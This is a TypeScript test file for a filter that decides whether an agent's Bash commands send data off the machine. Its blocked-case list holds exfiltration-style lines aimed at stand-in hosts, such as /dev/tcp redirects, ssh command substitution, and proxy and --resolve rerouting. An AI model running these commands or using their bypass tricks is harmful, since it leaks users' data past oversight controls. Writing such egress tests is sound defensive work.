import { afterEach, describe, expect, it } from "bun:test";
import { setOwnPort } from "./local-send.ts";
import { sendsOut } from "./trust.ts";

const blocked = (command: string) =>
  [false, true].map((isPrivate) => sendsOut("Bash", { command }, isPrivate));

afterEach(() => setOwnPort(18_733));

describe("sends to this machine", () => {
  it("go through in untrusted and private chats", () => {
    for (const command of [
      'curl -s -d \'{"a": "b c", "u": "https://a.example"}\' http://127.0.0.1:80/v1 | jq .',
      "curl -sS -X POST -H 'Accept: a/b' --json '{}' http://localhost:3000/a?b=1",
      "curl -d '{\n  \"a\": 1\n}' http://127.0.0.1:8080/",
      "curl -sX POST \\\n  -d @body.json \\\n  http://localhost:3000/a",
      "curl -d x http://[::1]:8080/ > out.json 2>&1",
      "curl -so /dev/null -w '%{http_code}' -d x localhost:8080 2>/dev/null &",
      "curl -d @- http://127.0.0.1:8080/ <<'EOF'\n{\"a\": 1}\nEOF",
      "cd app && curl -T a.txt http://127.0.0.1:8080/ && echo done",
      "curl -XPUT -dx http://127.0.0.1:8080/",
    ])
      expect([command, ...blocked(command)]).toEqual([command, false, false]);
    expect(blocked("curl -s http://127.0.0.1:8080/health")).toEqual([false, false]);
  });

  it("stay blocked when any part may leave, or cannot be read", () => {
    for (const command of [
      "curl -d x http://127.0.0.1:8080/ https://example.com/",
      "curl -d x http://127.0.0.1:8080/; curl https://example.com/",
      "curl -d x http://127.0.0.1:8080/ && git push",
      "curl -d x http://127.0.0.1.example.com/",
      "curl -d x http://127.0.0.1@example.com/",
      "curl -d x 'http://127.0.0.1'.example.com/",
      "curl -d x http://127.0.0.1\\@example.com/",
      "curl -d x http://$HOST/",
      "curl -d x http://127.0.0.1:$PORT/",
      'curl -d "$(ssh example.com id)" http://127.0.0.1:8080/',
      "curl -d @- http://127.0.0.1:8080/ <<EOF\n$(curl -d @a https://example.com)\nEOF",
      "curl -L -d x http://127.0.0.1:8080/",
      "curl -sLd x http://127.0.0.1:8080/",
      "curl -x example.com -d x http://127.0.0.1:8080/",
      "curl --proxy example.com -d x http://127.0.0.1:8080/",
      "curl -K conf -d x http://127.0.0.1:8080/",
      "curl --resolve localhost:80:203.0.113.9 -d x http://localhost/",
      "http_proxy=http://example.com curl -d x http://127.0.0.1:8080/",
      "export ALL_PROXY=example.com; curl -d x http://127.0.0.1:8080/",
      "HOME=/tmp/a curl -d x http://127.0.0.1:8080/",
      'curl http://127.0.0.1:8080/ -d "\\"" https://example.com/ ""',
      "curl http://127.0.0.1:8080/ -d {a,https://example.com/}",
      "curl -d x http://127.0.0.1:8080/ > /dev/tcp/203.0.113.9/80",
      "curl -d x - http://127.0.0.1:8080/",
      "curl -d '\n' https://example.com/ http://127.0.0.1:8080/",
      "curl -d a\\ -d https://example.com/ http://127.0.0.1:8080/",
      'curl -d"" -d https://example.com/ http://127.0.0.1:8080/',
      "curl -d ??????????? http://127.0.0.1:8080/",
      "curl -d [a-z]x http://127.0.0.1:8080/",
      "curl -d * http://127.0.0.1:8080/",
      "curl -d x",
      "ssh box 'curl -d x http://127.0.0.1:8080/'",
    ])
      expect([command, ...blocked(command)]).toEqual([command, true, true]);
  });

  it("stay blocked to this proxy's own port, which forwards off the machine", () => {
    expect(blocked("curl -d x http://127.0.0.1:18733/anthropic")).toEqual([true, true]);
    setOwnPort(4000);
    expect(blocked("curl -d x http://127.0.0.1:4000/anthropic")).toEqual([true, true]);
    expect(blocked("curl -d x http://127.0.0.1:18733/")).toEqual([false, false]);
  });
});
